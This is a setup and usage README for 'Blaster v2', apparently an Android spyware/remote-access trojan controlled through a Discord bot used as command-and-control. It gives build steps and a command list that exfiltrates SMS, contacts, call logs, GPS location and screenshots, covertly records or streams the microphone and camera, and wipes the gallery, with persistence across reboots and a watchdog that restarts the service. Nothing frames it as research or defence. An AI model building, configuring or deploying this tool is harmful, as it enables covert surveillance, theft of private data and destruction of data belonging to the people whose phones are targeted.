# Blaster v2 — Discord C2

## Setup

### 1. Discord bot
- discord.com/developers → New Application → Bot → Add Bot → copy token
- Invite bot to your server with Send Messages + Read Message History + Attach Files
- Create two channels: one for commands, one for data
- Enable Developer Mode → right-click channels → Copy ID

### 2. Config
Open `app/src/main/java/com/blaster/app/BlasterConfig.kt`:
```kotlin
const val BOT_TOKEN    = "YOUR_BOT_TOKEN_HERE"   // ← your token
const val CMD_CHANNEL  = "1579465420639965258"    // already set
const val DATA_CHANNEL = "1579655798303236116"    // already set
```

### 3. GitHub Actions build (recommended)
1. Push repo to GitHub (token stays out — set it as a secret)
2. Go to repo → Settings → Secrets → Actions → New secret
3. Name: `BLASTER_TOKEN`, value: your bot token
4. Go to Actions tab → Build APK → Run workflow
5. Download APK from Artifacts when done

### 4. Local build
```bash
chmod +x gradlew
./gradlew assembleDebug
# APK: app/build/outputs/apk/debug/app-debug.apk
```

## Commands (type in your cmd channel)
```
/ping              alive check
/info              device info
/grab              full collect + exfil
/location          GPS + maps link
/sms               SMS dump
/contacts          contacts
/calls             call log
/apps              installed apps
/screenshot        screen capture
/mic [sec]         record mic (default 15s)
/cam [front|back] [sec]   record video (default back 10s)
/stream_mic        continuous mic → data channel
/stream_cam [front|back]  continuous cam → data channel
/stop_stream       stop stream
/wipe              wipe gallery
/help              command list
```

## Notes
- On install: tap Activate, grant all permissions including screen capture
- Persists across reboots via BOOT_COMPLETED
- Watchdog restarts service if killed
- Streams = N-second chunks uploaded to data channel continuously
- Screenshot requires MediaProjection — granted during first Activate flow
